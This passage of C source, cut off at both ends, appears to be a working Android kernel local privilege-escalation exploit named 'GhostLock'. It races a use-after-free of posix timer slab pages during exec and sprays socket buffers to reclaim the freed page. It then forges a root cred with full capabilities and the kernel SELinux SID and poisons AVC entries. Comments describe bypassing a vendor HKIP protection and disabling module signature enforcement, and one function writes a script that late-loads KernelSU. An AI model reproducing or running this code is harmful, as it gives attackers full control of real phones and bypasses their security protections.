        if (waitid(P_PID, (id_t)pid, si, WEXITED | WNOHANG | WNOWAIT))
            return -1;
        if (si->si_pid == pid)
            return 0;
        nanosleep(&pause, NULL);
    }
    return -1;
}

static long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long)ts.tv_sec * 1000 + ts.tv_nsec / 1000000;
}

static void park_forever(const char *why)
{
    logf("[!] %s -- parking without reap (zombie held)\n", why);
    fflush(stdout);
    for (;;)
        pause();
}

/* Success path for `fake`: the parked process keeps the reclaimed page alive
 * so the child's fake cred stays valid; a reboot is the cleanup. */
static void hold_forever(void)
{
    logf("[+] done; fake cred page held by this process, reboot to clean\n");
    fflush(stdout);
    for (;;)
        pause();
}

/*
 * Stale timer node layout inside the reclaimed order-1 page.
 *   zero: parent=0 -> rb_erase writes 0 to target.
 *   fake: parent=node -> rb_erase writes node to target (task->cred); the
 *         fake cred fields are overlaid at the same offset by run_plant.
 */
static void build_payload(unsigned char *buf, size_t off,
                          unsigned long long parent, unsigned long long target)
{
    memset(buf, 0, SOCKBUF);
    *(unsigned long long *)(buf + off + 0x00) = parent;
    *(unsigned long long *)(buf + off + 0x10) = target;
}

/* GhostLock's final stage, reduced to its root-child handoff. */
static int write_ksu_script(void)
{
    static const char script[] =
        "#!/system/bin/sh\n"
        "echo \"[ksu] start uid=$(id -u) selinux=$(getenforce)\"\n"
        "grep -E '^(Cap|Seccomp)' /proc/self/status\n"
        "PKG=me.weishu.kernelsu\n"
        "APK=$(pm path \"$PKG\" 2>/dev/null | head -1 | cut -d: -f2)\n"
        "KSUD=''\n"
        "if [ -n \"$APK\" ]; then "
        "KSUD=\"$(dirname \"$APK\")/lib/arm64/libksud.so\"; fi\n"
        "[ -x \"$KSUD\" ] || KSUD=$(find /data/app -path "
        "'*/me.weishu.kernelsu*/lib/arm64/libksud.so' 2>/dev/null | head -1)\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/local/tmp/ksud\n"
        "[ -x \"$KSUD\" ] || KSUD=/data/adb/ksu/bin/ksud\n"
        "if [ ! -x \"$KSUD\" ]; then echo '[ksu] ksud missing'; exit 1; fi\n"
        "echo \"[ksu] ksud=$KSUD version=$(\"$KSUD\" --version 2>&1 | head -1)\"\n"
        "\"$KSUD\" late-load --allow-shell "
        "--package-name me.weishu.kernelsu\n"
        "echo \"[ksu] late-load rc=$?\"\n"
        "i=0\n"
        "while [ $i -lt 50 ]; do\n"
        "  grep -q '^kernelsu ' /proc/modules && break\n"
        "  i=$((i+1)); sleep 0.1\n"
        "done\n"
        "if grep -q '^kernelsu ' /proc/modules; then echo KSU_LOADED; "
        "else echo KSU_MISSING; fi\n"
        "echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
        "echo \"[ksu] enforce=$(getenforce)\"\n";
    ssize_t n;
    int fd, rc = 0;

    fd = open("/data/local/tmp/ksu_stage.sh",
              O_WRONLY | O_CREAT | O_TRUNC, 0755);
    if (fd < 0)
        return -1;
    n = write(fd, script, sizeof(script) - 1);
    if (n != (ssize_t)(sizeof(script) - 1))
        rc = -1;
    if (close(fd))
        rc = -1;
    if (chmod("/data/local/tmp/ksu_stage.sh", 0755))
        rc = -1;
    return rc;
}

static int read_panic_on_warn(void)
{
    FILE *f = fopen("/proc/sys/kernel/panic_on_warn", "r");
    int value = -1;

    if (f)
    {
        if (fscanf(f, "%d", &value) != 1)
            value = -1;
        fclose(f);
    }
    logf("[ksu] panic_on_warn=%d\n", value);
    return value;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 2 ? "fake" : "zero", attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static int ensure_pool(void)
{
    int snd = 16 << 20;

    if (!g_pool_n)
    {
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
                break;
            setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
            setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
            g_pool_n++;
        }
    }
    if (g_pool_n < SPRAY_THREADS * 32)
    {
        logf("[-] only %d spray sockets (need %d)\n", g_pool_n,
             SPRAY_THREADS * 32);
        return -1;
    }
    logf("[+] spray pool=%d sockets, %d per thread\n", g_pool_n,
         g_pool_n / SPRAY_THREADS);
    return 0;
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst))
    {
        /* Failure paths join these threads without releasing them. */
        if (atomic_load(&g_stop_spray))
            return NULL;
        sched_yield();
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void spray_join(pthread_t *th, const int *created)
{
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (created[i])
            (void)pthread_join(th[i], NULL);
}

static void close_pipe(int p[2])
{
    for (int i = 0; i < 2; i++)
        if (p[i] >= 0)
        {
            close(p[i]);
            p[i] = -1;
        }
}

static void close_timer_go(void)
{
    if (g_timer_go_w >= 0)
    {
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int created[SPRAY_THREADS] = {0};
    int ready_p[2] = {-1, -1}, ack_p[2] = {-1, -1};
    int tid_p[2] = {-1, -1}, timer_go[2] = {-1, -1};
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed errno=%d (%s)\n", tag, errno, strerror(errno));
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    ready_p[1] = -1;
    close(ack_p[0]);
    ack_p[0] = -1;
    close(tid_p[1]);
    tid_p[1] = -1;
    close(timer_go[0]);
    timer_go[0] = -1;
    g_timer_go_w = timer_go[1];
    timer_go[1] = -1;
    char ch;
    int ready = read(ready_p[0], &ch, 1) == 1;
    close(ready_p[0]);
    ready_p[0] = -1;
    if (!ready)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_timer_go();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        res->retry = 1;
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    close(ack_p[1]);
    ack_p[1] = -1;
    int etid = 0;
    int got_tid = read(tid_p[0], &etid, sizeof(etid)) == sizeof(etid);
    close(tid_p[0]);
    tid_p[0] = -1;
    if (!got_tid)
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        close_timer_go();
        res->retry = 1;
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (!base)
            base = g_base;
        if (!base || base < 0xfffe000000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            close_timer_go();
            res->retry = 1;
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        close_timer_go();
        res->retry = 1;
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    /*
     * The victim slab must be ours end to end: a single foreign k_itimer in
     * the same 8 KiB page keeps it off the buddy list forever, so the burst
     * can never see it (free_seen=0).  Draw again instead of racing a page
     * that cannot free.
     */
    if (slab_own < (int)(0x2000 / TIMER_ALLOC))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim slab shared (%d/%d own); retryable\n",
             tag, slab_own, (int)(0x2000 / TIMER_ALLOC));
        close_timer_go();
        res->retry = 1;
        return;
    }
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    /*
     * KASLR places the image inside a 4 GiB window, so the slide is the low
     * 32 bits of the call-site delta.  Vendor kernels may store call_site in
     * a 4-byte ftrace field (android15-8), leaving the high half garbage; a
     * result that is not 2 MiB aligned is unusable and must not feed the
     * static addresses embedded in the fake cred.
     */
    {
        unsigned long long slide = site0 - STATIC_TIMER_SITE;

        if ((slide & 0xfffULL) == 0 && (site0 >> 48) == 0xffffULL)
            g_slide = slide;
        else if (mode == 2)
        {
            /* The exec never ran, so the target can be reaped safely. */
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            close_timer_go();
            logf("[-] plant%d unusable slide=%#llx site0=%#llx; retryable\n",
                 tag, slide, site0);
            res->retry = 1;
            return;
        }
        else
            logf("[!] plant%d unusable slide=%#llx site0=%#llx (unused)\n",
                 tag, slide, site0);
    }

    {
        size_t off = (size_t)((V & 0x1fff) + TIMER_IT_OFF);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            close_timer_go();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800,
                                       0x100, 0x0};
            int fit = 0;

            if (off + CRED_REQ > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++)
            {
                size_t b = cand[i];

                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + CRED_REQ <= b)
                {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + TIMER_IT_OFF, target);
            /* rb_erase dirties uid/gid (c[1]) and leaves the erase target
             * in c[2]; the later zero plants repair both.  6.1's 4-byte
             * usage puts euid in c[2] as well, hence its own euid write. */
            c[3] = 0; /* euid/egid */
            c[4] = 0; /* fsuid/fsgid */
            if (CRED_UID_OFF == 8)
            {
                c[5] = 0; /* securebits */
                for (int i = 6; i <= 10; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            else
            {
                for (int i = 5; i <= 9; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            {
                size_t sec = CRED_UID_OFF == 8 ? 0x80 : 0x78;

                *(unsigned long long *)(payload + off + sec) =
                    page + blob; /* security */
                *(unsigned long long *)(payload + off + sec + 8) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 16) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 24) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 32) =
                    INIT_GROUPS_STATIC + g_slide;
            }
            /* SELinux's cred blob offset comes from the profile: 0 when it
             * is the only cred blob, 8 when landlock precedes it. */
            *(unsigned int *)(payload + blob + SELINUX_CRED_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_CRED_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else if (mode == 3)
        {
            unsigned long long A = V + TIMER_IT_OFF;
            int b = g_bit_pid & 7;
            int j = (g_bit_pid >> 3) & 0xffff;
            int chosen = -1;

            for (int i2 = 0; i2 < 8; i2++)
                if (((A >> (8 * i2)) >> b) & 1ULL) { chosen = i2; break; }
            if (chosen < 0)
            {
                logf("[-] plant%d bitset: no byte of A has bit %d set\n", tag, b);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            {
                unsigned long long W = g_bitmap_base + (unsigned long long)j
                                       - (unsigned long long)chosen;

                build_payload(payload, off, A, W);
                logf("[+] plant%d bitset pid=%d j=%d b=%d i=%d W=%#llx A=%#llx\n",
                     tag, g_bit_pid, j, b, chosen, W, A);
            }
        }
        else if (mode == 4)
        {
            /*
             * avc poison: write the pointer A so that avd.allowed (node+0xc,
             * u32) gets the bits in g_poison_mask (e.g. CAP_TO_MASK of
             * CAP_SETUID = 0x80).  Writing 8 bytes at node+0xc-s puts A's
             * byte s at node+0xc, so allowed = low32(A >> 8*s).  s = 0..2
             * stays clear of the tclass field at node+8..9 (node+10..11 is
             * padding).
             */
            unsigned long long A = V + TIMER_IT_OFF;
            unsigned long long M = (unsigned long long)g_poison_mask;
            int s = -1;

            for (int i2 = 0; i2 < 3; i2++)
                if (((A >> (8 * i2)) & M) == M) { s = i2; break; }
            if (s < 0)
            {
                logf("[-] plant%d avc poison: A=%#llx has no usable bit\n",
                     tag, A);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            g_poison_target = g_poison_node + 12 - (unsigned long long)s;
            build_payload(payload, off, A, g_poison_target);
            logf("[+] plant%d avc poison s=%d target=%#llx A=%#llx\n",
                 tag, s, g_poison_target, A);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/%d base=%#llx\n",
             tag, V, V + TIMER_IT_OFF, pfn, slab_pfn, g_slide, nrec, slab_own,
             (int)(0x2000 / TIMER_ALLOC), g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            if (pthread_create(&th[i], NULL, spray_thread, &args[i]) == 0)
                created[i] = 1;
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    logf("[+] plant%d spray armed, releasing target\n", tag);
    long go_ms = now_ms();
    if (g_timer_go_w >= 0)
    {
        ssize_t wn;
        int werr = 0;

        do
            wn = write(g_timer_go_w, "x", 1);
        while (wn < 0 && errno == EINTR);
        if (wn != 1)
            werr = errno;
        close_timer_go();
        if (wn != 1)
        {
            /* No go byte reached the target, so its exec never started and
             * no stale node exists.  Reap it and retry. */
            logf("[-] plant%d timer go failed errno=%d; retryable\n", tag, werr);
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            spray_join(th, created);
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            free(payload);
            payload = NULL;
            res->retry = 1;
            return;
        }
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        logf("[-] plant%d no zombie after %ldms; holding child\n", tag,
             now_ms() - go_ms);
        {
            char pth[64], b[1024]; int fd; ssize_t rn;
            snprintf(pth, sizeof(pth), "/proc/%d/status", T);
            fd = open(pth, O_RDONLY);
            if (fd >= 0) { rn = read(fd, b, sizeof(b)-1); if (rn > 0) { b[rn]=0; for (int k=0;k<rn;k++) if (b[k]=='\n') b[k]=' '; logf("[dbg] %s\n", b); } close(fd); }
            snprintf(pth, sizeof(pth), "/proc/%d/syscall", T);
            fd = open(pth, O_RDONLY); if (fd >= 0) { rn = read(fd, b, sizeof(b)-1); if (rn>0){b[rn]=0; logf("[dbg] syscall: %s\n", b);} close(fd); }
            snprintf(pth, sizeof(pth), "/proc/%d/wchan", T);
            fd = open(pth, O_RDONLY); if (fd >= 0) { rn = read(fd, b, sizeof(b)-1); if (rn>0){b[rn]=0; logf("[dbg] wchan: %s\n", b);} close(fd); }
            snprintf(pth, sizeof(pth), "/proc/%d/stack", T);
            fd = open(pth, O_RDONLY); if (fd >= 0) { rn = read(fd, b, sizeof(b)-1); if (rn>0){b[rn]=0; logf("[dbg] stack: %s\n", b);} close(fd); }
            snprintf(pth, sizeof(pth), "/proc/%d/task", T);
            DIR *d = opendir(pth);
            if (d) { struct dirent *e; while ((e = readdir(d))) { if (e->d_name[0]=='.') continue;
                snprintf(pth, sizeof(pth), "/proc/%d/task/%s/stat", T, e->d_name);
                fd = open(pth, O_RDONLY);
                if (fd >= 0) { rn = read(fd, b, sizeof(b)-1); if (rn>0){b[rn]=0; logf("[dbg] task %s: %s\n", e->d_name, b);} close(fd); } }
              closedir(d); }
        }
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d after %ldms\n",
         tag, T, etid, si.si_code, si.si_status, now_ms() - go_ms);
    if (si.si_code == CLD_KILLED && si.si_status == SIGSEGV)
    {
        int st = 0;

        /* exec got past exec_mmap (down_write_killable succeeded) and hit
         * the vendor HKIP pid-state BUG at commit_creds: no stale node. */
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        waitpid(T, &st, 0);
        logf("[-] plant%d race missed (hkip BUG path); retryable\n", tag);
        res->retry = 1;
        free(payload);
        return;
    }
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    spray_join(th, created);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie, retryable\n", tag);
        g_held++;
        res->retry = 1;
        free(payload);
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + TIMER_IT_OFF;
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            {
                int efd = open("/proc/self/exe", O_RDONLY);
                if (efd >= 0) {
                    dup2(efd, 9);
                    if (efd != 9) close(efd);
                }
            }
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = shell_mode ? "shell" : (g_fake_stage ? "fake" : (g_modtest ? "modtest" : "verify"));
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                char *const ep[] = {(char *)"PATH=/system/bin:/system/xbin", NULL};

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

static void log_status_caps(const char *tag)
{
    char b[4096];
    int fd = open("/proc/self/status", O_RDONLY);
    ssize_t rn;
    char *p;

    if (fd < 0)
    {
        logf("[%s] status open errno=%d\n", tag, errno);
        return;
    }
    rn = read(fd, b, sizeof(b) - 1);
    close(fd);
    if (rn <= 0)
        return;
    b[rn] = 0;
    p = b;
    while (p && *p)
    {
        char *e = strchr(p, '\n');

        if (e)
            *e = 0;
        if (!strncmp(p, "Cap", 3) || !strncmp(p, "Uid:", 4) ||
            !strncmp(p, "Gid:", 4) || !strncmp(p, "Groups:", 7) ||
            !strncmp(p, "Seccomp:", 8) || !strncmp(p, "NoNewPrivs:", 11))
            logf("[%s] %s\n", tag, p);
        if (!e)
            break;
        p = e + 1;
    }
    fd = open("/proc/self/attr/current", O_RDONLY);
    if (fd >= 0)
    {
        char c[128];
        ssize_t n = read(fd, c, sizeof(c) - 1);

        close(fd);
        if (n > 0)
        {
            while (n > 0 && (c[n - 1] == '\n' || c[n - 1] == 0))
                n--;
            c[n] = 0;
            logf("[%s] selinux=%s\n", tag, c);
        }
    }
}

/*
 * modtest: we are post-setuid(0), euid 0, cap_effective/permitted 0, and the
 * pid's HKIP uid-root bit is set (commit_creds -> hkip_update_xid_root).
 * Exec would recompute caps through cap_bprm_creds_from_file, which on this
 * kernel leaves them empty (handle_privileged_root does not apply), so stay
 * in this process: the parent plants cred->cap_effective (CAP_SYS_MODULE)
 * and zeroes sig_enforce, then we call init_module().
 */
static unsigned long long read_capeff(void)
{
    FILE *f = fopen("/proc/self/status", "r");
    char line[256];
    unsigned long long v = 0;

    if (!f)
        return 0;
    while (fgets(line, sizeof(line), f))
    {
        if (!strncmp(line, "CapEff:", 7))
        {
            v = strtoull(line + 7, NULL, 16);
            break;
        }
    }
    fclose(f);
    return v;
}

/*
 * Rewrite the ko's undefined symbols to absolute kernel addresses
 * (g_ko_syms static addr + KASLR slide), so the kernel's simplify_symbols()
 * skips the export lookup.  Symbols already section-relative (stub edits in
 * the ko) are left alone.
 */
static int patch_ko_syms(unsigned char *buf, long len, unsigned long long slide)
{
